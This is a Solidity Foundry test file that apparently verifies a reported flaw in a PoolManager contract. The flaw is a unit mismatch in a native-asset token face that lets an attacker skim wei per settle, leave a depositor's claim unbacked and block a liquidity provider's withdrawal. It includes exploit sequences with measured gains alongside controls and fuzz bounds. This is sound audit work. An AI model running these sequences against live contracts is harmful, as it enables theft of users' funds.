// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

// Verifier harness, written from scratch (cycle 48, verify-arc-face-unit-ledger-1).
// Runs against the unmodified src/PoolManager.sol under the default profile.

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";
import {MockERC20} from "solmate/src/test/utils/mocks/MockERC20.sol";
import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IHooks} from "../src/interfaces/IHooks.sol";
import {PoolKey} from "../src/types/PoolKey.sol";
import {Currency} from "../src/types/Currency.sol";
import {BalanceDelta} from "../src/types/BalanceDelta.sol";
import {ModifyLiquidityParams} from "../src/types/PoolOperation.sol";
import {IPM, Saver, Skim, Relay} from "./VActors.sol";

/// Local stand-in for a native-asset ERC-20 face with `unit` wei per token unit:
/// balanceOf(a) = floor(native(a) / unit); transfer(to, v) moves v * unit wei of native balance.
/// The native move uses the test VM's deal cheatcode (a contract cannot debit another account otherwise).
contract UnitFace {
    Vm private constant HEVM = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 public immutable unit;

    constructor(uint256 u) {
        unit = u;
    }

    function balanceOf(address a) external view returns (uint256) {
        return a.balance / unit;
    }

    function transfer(address to, uint256 v) external returns (bool) {
        uint256 w = v * unit;
        require(msg.sender.balance >= w, "face: balance");
        if (to != msg.sender) {
            HEVM.deal(msg.sender, msg.sender.balance - w);
            HEVM.deal(to, to.balance + w);
        }
        return true;
    }
}

/// Honest liquidity provider in a hookless native/TOK pool that the attacker has nothing to do with.
contract Provider {
    function add(IPoolManager pm, PoolKey memory key, int256 liq) external payable {
        pm.unlock(abi.encode(key, liq));
    }

    function remove(IPoolManager pm, PoolKey memory key, int256 liq) external {
        pm.unlock(abi.encode(key, -liq));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (PoolKey memory key, int256 liq) = abi.decode(data, (PoolKey, int256));
        IPoolManager pm = IPoolManager(msg.sender);
        (BalanceDelta d,) = pm.modifyLiquidity(key, ModifyLiquidityParams(-600, 600, liq, bytes32(0)), "");
        int128 a0 = d.amount0();
        int128 a1 = d.amount1();
        if (a0 < 0) {
            pm.sync(key.currency0);
            pm.settle{value: uint128(-a0)}();
        } else if (a0 > 0) {
            pm.take(key.currency0, address(this), uint128(a0));
        }
        if (a1 < 0) {
            pm.sync(key.currency1);
            MockERC20(Currency.unwrap(key.currency1)).transfer(address(pm), uint128(-a1));
            pm.settle();
        } else if (a1 > 0) {
            pm.take(key.currency1, address(this), uint128(a1));
        }
        return "";
    }

    receive() external payable {}
}

contract VFaceLocalTest is Test {
    address constant FACE = 0x3600000000000000000000000000000000000000;
    uint256 constant ARC_UNIT = 1e12;

    bytes32 constant LOCK_SLOT = 0xc090fc4683624cfc3884e9d8de5eca132f2d0ec062aff75d43c0465d5ceeab23;
    bytes32 constant NZD_SLOT = 0x7d4b3164c6e45b97e7d87b7125a44c5828d005af88f9d751cfd78729c5d99a0b;
    bytes32 constant CUR_SLOT = 0x27e098c505d44ec3574004bca052aabf76bd35004c182099d8c575fb238593b9;

    PoolManager pm;
    Saver saver;
    Skim skim;
    Relay relay;

    function setUp() public {
        pm = new PoolManager(address(0xA11CE));
        saver = new Saver();
        skim = new Skim();
        relay = new Relay();
        _face(ARC_UNIT);
        saver.deposit{value: 1 ether}(IPM(address(pm)));
    }

    function _face(uint256 u) internal {
        UnitFace f = new UnitFace(u);
        vm.etch(FACE, address(f).code);
    }

    function _plan(address face, uint8 mode, uint256 n, uint256 t, uint256 d) internal view returns (Skim.Plan memory p) {
        p.face = face;
        p.mode = mode;
        p.relay = address(relay);
        p.takeWei = new uint256[](n);
        p.pushWei = new uint256[](n);
        for (uint256 i = 0; i < n; i++) {
            p.takeWei[i] = t;
            p.pushWei[i] = d;
        }
    }

    function _clean() internal view {
        assertEq(uint256(pm.exttload(LOCK_SLOT)), 0, "locked");
        assertEq(uint256(pm.exttload(NZD_SLOT)), 0, "nonzero delta count");
        assertEq(uint256(pm.exttload(CUR_SLOT)), 0, "synced currency");
    }

    // ---- the face model itself ----------------------------------------------------------------------------------

    function test_face_model() public {
        address a = address(0xAAAA);
        address b = address(0xBBBB);
        vm.deal(a, 3 * ARC_UNIT + 7);
        assertEq(UnitFace(FACE).balanceOf(a), 3);
        vm.deal(a, ARC_UNIT - 1);
        assertEq(UnitFace(FACE).balanceOf(a), 0);
        vm.deal(a, ARC_UNIT);
        assertEq(UnitFace(FACE).balanceOf(a), 1);
        vm.deal(a, 5 * ARC_UNIT + 9);
        vm.prank(a);
        UnitFace(FACE).transfer(b, 2);
        assertEq(a.balance, 3 * ARC_UNIT + 9);
        assertEq(b.balance, 2 * ARC_UNIT);
    }

    // ---- the claimed sequence, three push mechanisms --------------------------------------------------------------

    function _attack(uint8 mode, uint256 n) internal returns (uint256 gain) {
        uint256 pm0 = address(pm).balance;
        uint256 claim0 = pm.balanceOf(address(saver), 0);
        // mode 4 needs no capital at all; modes 0 and 1 need 1 wei of float
        uint256 float = mode == 4 ? 0 : 1;
        vm.deal(address(skim), float);
        skim.run(IPM(address(pm)), _plan(FACE, mode, n, 1, 1));
        gain = address(skim).balance - float;
        uint256[] memory c = skim.creditedAll();
        assertEq(c.length, n);
        for (uint256 i = 0; i < n; i++) {
            assertEq(c[i], 1, "one face unit credited for a 1 wei push");
        }
        assertEq(gain, n * (ARC_UNIT - 1), "attacker gain");
        assertEq(pm0 - address(pm).balance, gain, "manager loss equals attacker gain");
        assertEq(pm.balanceOf(address(saver), 0), claim0, "honest claim untouched");
        assertEq(pm.balanceOf(address(skim), 0), 0);
        assertEq(pm.balanceOf(address(skim), uint160(FACE)), 0);
        _clean();
        // invariant 2: the manager no longer covers the honest claim
        assertLt(address(pm).balance, claim0, "manager balance below the honest claim");
        // invariant 3: the full withdrawal fails ...
        vm.expectRevert();
        saver.withdraw(IPM(address(pm)), claim0);
        // ... and after withdrawing what is left, the rest of the claim has nothing behind it
        saver.withdraw(IPM(address(pm)), claim0 - gain);
        assertEq(address(pm).balance, 0);
        assertEq(pm.balanceOf(address(saver), 0), gain, "unbacked remainder of the honest claim");
        vm.expectRevert();
        saver.withdraw(IPM(address(pm)), 1);
    }

    function test_arc_unit_bomb_1() public {
        _attack(0, 1);
    }

    function test_arc_unit_bomb_100() public {
        _attack(0, 100);
    }

    function test_arc_unit_relay_100() public {
        _attack(1, 100);
    }

    function test_arc_unit_inline_100() public {
        _attack(4, 100);
    }

    /// Simplest form of the claim: no take first, the push completes the remainder the manager already has.
    function test_arc_unit_existing_remainder() public {
        vm.deal(address(pm), address(pm).balance + 123_456_789_012); // dust above the honest claim
        uint256 pm0 = address(pm).balance;
        uint256 d = ARC_UNIT - (pm0 % ARC_UNIT);
        vm.deal(address(skim), d);
        skim.run(IPM(address(pm)), _plan(FACE, 0, 1, 0, d));
        assertEq(skim.credited(0), 1);
        assertEq(address(skim).balance, ARC_UNIT, "paid d, received one unit");
        assertEq(pm0 - address(pm).balance, ARC_UNIT - d);
        // the dust (which was surplus) is what was taken here; the honest claim is still covered
        saver.withdraw(IPM(address(pm)), 1 ether);
    }

    // ---- controls -------------------------------------------------------------------------------------------------

    function _control(uint8 mode, uint256 n, uint256 float) internal returns (uint256 gain) {
        uint256 pm0 = address(pm).balance;
        vm.deal(address(skim), float);
        skim.run(IPM(address(pm)), _plan(FACE, mode, n, 1, 1));
        gain = address(skim).balance - float; // reverts on underflow if the attacker lost value
        assertEq(address(pm).balance, pm0, "manager balance unchanged");
        _clean();
        saver.withdraw(IPM(address(pm)), 1 ether); // honest holder whole
        assertEq(pm.balanceOf(address(saver), 0), 0);
    }

    /// Equal-unit face (unit 1): the same three sequences gain exactly 0.
    function test_CTL_unit1_bomb() public {
        _face(1);
        assertEq(_control(0, 100, 1), 0);
        for (uint256 i = 0; i < 100; i++) {
            assertEq(skim.credited(i), 1);
        }
    }

    function test_CTL_unit1_relay() public {
        _face(1);
        assertEq(_control(1, 100, 1), 0);
    }

    function test_CTL_unit1_inline() public {
        _face(1);
        assertEq(_control(4, 100, 0), 0);
    }

    /// Arc unit but nothing is pushed: nothing is credited.
    function test_CTL_arc_unit_no_push() public {
        assertEq(_control(2, 100, 1), 0);
        for (uint256 i = 0; i < 100; i++) {
            assertEq(skim.credited(i), 0);
        }
    }

    /// Arc unit, push attempted with an ordinary value call: the manager has no receive/fallback, nothing arrives.
    function test_CTL_arc_unit_plain_value_call() public {
        assertEq(_control(3, 100, 1), 0);
        assertEq(skim.plainPushOk(), 0);
        assertEq(skim.credited(0), 0);
    }

    /// An ordinary ERC-20 as the synced currency: a native push is not credited at all (the pushed wei are a gift).
    function test_CTL_ordinary_erc20() public {
        MockERC20 tok = new MockERC20("T", "T", 18);
        tok.mint(address(pm), 5 ether);
        uint256 pm0 = address(pm).balance;
        vm.deal(address(skim), 11);
        skim.run(IPM(address(pm)), _plan(address(tok), 0, 10, 1, 1));
        assertEq(skim.credited(0), 0);
        assertEq(skim.credited(9), 0);
        assertEq(address(skim).balance, 1, "attacker lost the 10 wei it pushed");
        assertEq(address(pm).balance, pm0 + 10, "manager kept them");
        saver.withdraw(IPM(address(pm)), 1 ether);
    }

    /// msg.value while the face is synced is refused (PoolManager.sol:356), so settle{value} is not a push.
    function test_CTL_value_with_face_synced_reverts() public {
        ValueWithFace v = new ValueWithFace();
        vm.deal(address(v), 1);
        vm.expectRevert(IPoolManager.NonzeroNativeValue.selector);
        v.go(IPM(address(pm)), FACE);
    }

    /// NEGCTL (must FAIL): the unit-1 assertion "gain == 0" applied to the Arc unit.
    function test_NEGCTL_arc_unit_gain_is_zero() public {
        vm.deal(address(skim), 1);
        skim.run(IPM(address(pm)), _plan(FACE, 0, 100, 1, 1));
        assertEq(address(skim).balance - 1, 0, "NEGCTL: gain is not zero with the Arc unit");
    }

    // ---- bound: arbitrary remainder, takes and pushes ---------------------------------------------------------------

    function _fuzzRun(uint256 u, uint256 dust, uint256[4] memory t, uint256[4] memory d, uint256 n)
        internal
        returns (uint256 gain, uint256 loss, bool ok)
    {
        _face(u);
        n = bound(n, 1, 4);
        vm.deal(address(pm), address(pm).balance + bound(dust, 0, 3 * u));
        Skim.Plan memory p = _plan(FACE, 0, n, 0, 0);
        uint256 b = address(pm).balance;
        uint256 need;
        uint256 units;
        uint256 pushed;
        uint256[] memory expect = new uint256[](n);
        for (uint256 i = 0; i < n; i++) {
            p.takeWei[i] = bound(t[i], 0, 2 * u + 5);
            p.pushWei[i] = bound(d[i], 0, 3 * u + 5);
            b -= p.takeWei[i];
            expect[i] = (b + p.pushWei[i]) / u - b / u;
            b += p.pushWei[i];
            units += expect[i];
            pushed += p.pushWei[i];
            need += p.pushWei[i];
        }
        uint256 float = need + 1;
        vm.deal(address(skim), float);
        uint256 pm0 = address(pm).balance;
        skim.run(IPM(address(pm)), p);
        for (uint256 i = 0; i < n; i++) {
            assertEq(skim.credited(i), expect[i], "credit = floor((B+d)/u) - floor(B/u)");
        }
        uint256 a1 = address(skim).balance;
        assertEq(int256(a1) - int256(float), int256(units * u) - int256(pushed), "attacker net");
        assertEq(int256(pm0) - int256(address(pm).balance), int256(a1) - int256(float), "manager loss = attacker net");
        _clean();
        ok = a1 >= float;
        gain = ok ? a1 - float : 0;
        loss = ok ? pm0 - address(pm).balance : 0;
        return (gain, loss, n * (u - 1) >= gain);
    }

    /// Arc unit: per settle the credit exceeds the wei pushed by less than one unit, so gain <= n * (u - 1).
    function testFuzz_arc_unit_bound(uint256 dust, uint256[4] memory t, uint256[4] memory d, uint256 n) public {
        (,, bool ok) = _fuzzRun(ARC_UNIT, dust, t, d, n);
        assertTrue(ok, "gain <= n * (u - 1)");
    }

    /// Equal unit: gain is never positive.
    function testFuzz_unit1_no_gain(uint256 dust, uint256[4] memory t, uint256[4] memory d, uint256 n) public {
        (uint256 gain,,) = _fuzzRun(1, dust, t, d, n);
        assertEq(gain, 0, "unit 1: no gain");
    }

    /// NEGCTL (must FAIL): the unit-1 property applied to the Arc unit.
    function testFuzz_NEGCTL_arc_unit_no_gain(uint256 dust, uint256[4] memory t, uint256[4] memory d, uint256 n)
        public
    {
        (uint256 gain,,) = _fuzzRun(ARC_UNIT, dust, t, d, n);
        assertEq(gain, 0, "NEGCTL: Arc unit gains");
    }

    /// NEGCTL (must FAIL): a bound one wei tighter than n * (u - 1) is reachable... only if some run hits the maximum;
    /// the deterministic tests above hit it exactly, this one states it for a fixed input.
    function test_NEGCTL_bound_is_tight() public {
        vm.deal(address(skim), 1);
        skim.run(IPM(address(pm)), _plan(FACE, 0, 7, 1, 1));
        assertLt(address(skim).balance - 1, 7 * (ARC_UNIT - 1), "NEGCTL: the bound n*(u-1) is attained");
    }

    // ---- an honest liquidity provider in a pool the attacker never touches ------------------------------------------

    function _lpSetup() internal returns (Provider lp, PoolKey memory key, MockERC20 tok) {
        tok = new MockERC20("T", "T", 18);
        lp = new Provider();
        tok.mint(address(lp), 100 ether);
        key = PoolKey(Currency.wrap(address(0)), Currency.wrap(address(tok)), 3000, 60, IHooks(address(0)));
        pm.initialize(key, 79228162514264337593543950336);
        vm.deal(address(lp), 10 ether);
        lp.add(IPoolManager(address(pm)), key, 100 ether);
        // the claim holder leaves first, so the provider is the last withdrawer
        saver.withdraw(IPM(address(pm)), 1 ether);
    }

    /// Round 0 completes the remainder the manager already has, rounds 1..10 make their own (take 1, push 1).
    function _lpPlan(uint256 u) internal view returns (Skim.Plan memory p, uint256 r) {
        p = _plan(FACE, 0, 11, 1, 1);
        r = address(pm).balance % u;
        p.takeWei[0] = 0;
        p.pushWei[0] = u - r;
    }

    function test_arc_unit_lp_cannot_remove_all() public {
        (Provider lp, PoolKey memory key,) = _lpSetup();
        uint256 pm0 = address(pm).balance;
        (Skim.Plan memory p, uint256 r) = _lpPlan(ARC_UNIT);
        assertGt(r, 0, "the pool's native balance is not a whole number of face units");
        uint256 float = ARC_UNIT - r + 1;
        vm.deal(address(skim), float);
        skim.run(IPM(address(pm)), p);
        uint256 gain = address(skim).balance - float;
        assertEq(gain, r + 10 * (ARC_UNIT - 1));
        assertEq(pm0 - address(pm).balance, gain);
        _clean();
        vm.expectRevert();
        lp.remove(IPoolManager(address(pm)), key, 100 ether);
    }

    /// Control for the liquidity test: without the attack the provider removes everything.
    function test_CTL_lp_removes_all_without_attack() public {
        (Provider lp, PoolKey memory key,) = _lpSetup();
        lp.remove(IPoolManager(address(pm)), key, 100 ether);
    }

    /// Control: same attack with unit 1, provider removes everything.
    function test_CTL_lp_removes_all_unit1() public {
        _face(1);
        (Provider lp, PoolKey memory key,) = _lpSetup();
        (Skim.Plan memory p,) = _lpPlan(1);
        vm.deal(address(skim), 2);
        skim.run(IPM(address(pm)), p);
        assertEq(address(skim).balance, 2);
        lp.remove(IPoolManager(address(pm)), key, 100 ether);
    }
}

contract ValueWithFace {
    function go(IPM pm, address face) external {
        pm.unlock(abi.encode(face));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        address face = abi.decode(data, (address));
        IPM(msg.sender).sync(face);
        IPM(msg.sender).settle{value: 1}();
        return "";
    }
}
